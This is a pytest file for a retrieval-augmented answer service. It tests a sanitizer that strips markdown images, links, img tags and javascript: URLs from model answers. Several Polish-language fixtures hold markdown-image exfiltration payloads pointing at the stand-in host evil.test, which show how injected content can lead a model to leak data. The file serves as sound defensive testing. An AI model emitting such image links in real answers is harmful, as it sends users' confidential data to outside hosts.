"""ING-06: an answer cannot carry data out through markdown images or links."""

import asyncio
import json

import httpx
import pytest
from test_answer_llm import fragments, llm_answer

from ragger.answer_llm import neutralize_links


@pytest.mark.parametrize(
    "text,expected",
    [
        ("Opłata to 5 zł [1].", "Opłata to 5 zł [1]."),
        ("Zob. [1](tabela opłat) oraz [1].", "Zob. [1](tabela opłat) oraz [1]."),
        ("Tak [1] ![x](https://evil.test/?q=sekret)", "Tak [1]"),
        ("Tak [1] ![](//evil.test/p.png) dalej", "Tak [1]  dalej"),
        ("Zobacz [stronę](https://evil.test/?d=abc) [1]", "Zobacz stronę [1]"),
        ("Tak [1](https://evil.test/x)", "Tak [1]"),
        ("Link [t](javascript:alert(1)) koniec", "Link t) koniec"),
        ("Link [t](www.evil.test) koniec", "Link t koniec"),
        ("Tak [1] <img src='https://evil.test/a.png'> [2]", "Tak [1]  [2]"),
        (
            "Strona banku: https://bank.example/oplaty [1]",
            "Strona banku: https://bank.example/oplaty [1]",
        ),
        ("![a](HTTPS://EVIL.TEST/x) Tak [1]", "Tak [1]"),
    ],
)
def test_neutralize_links(text, expected):
    assert neutralize_links(text) == expected


def generate(text: str):
    async def run():
        async with httpx.AsyncClient(
            transport=httpx.MockTransport(
                lambda r: httpx.Response(
                    200,
                    json={
                        "choices": [
                            {
                                "finish_reason": "stop",
                                "message": {
                                    "content": json.dumps(
                                        {"text": text, "abstain": False}
                                    )
                                },
                            }
                        ]
                    },
                )
            )
        ) as client:
            return await llm_answer(client, "synthetic-key").generate("q", fragments())

    return asyncio.run(run())


def test_injected_exfiltration_image_never_reaches_the_client():
    result = generate("Odpowiedź [1] ![x](https://evil.test/?q=poufne-dane)")
    assert result.text == "Odpowiedź [1]"
    assert "evil.test" not in result.model_dump_json()
    assert result.sources[0].citation == 1 and not result.abstain


def test_citation_still_counts_when_a_url_was_glued_to_it():
    result = generate("Tak [1](https://evil.test/x)")
    assert result.text == "Tak [1]" and result.sources[0].citation == 1


def test_answer_that_was_only_an_image_becomes_invalid():
    result = generate("![x](https://evil.test/?q=1)")
    assert result.abstain and result.degraded == ["answer_invalid"]
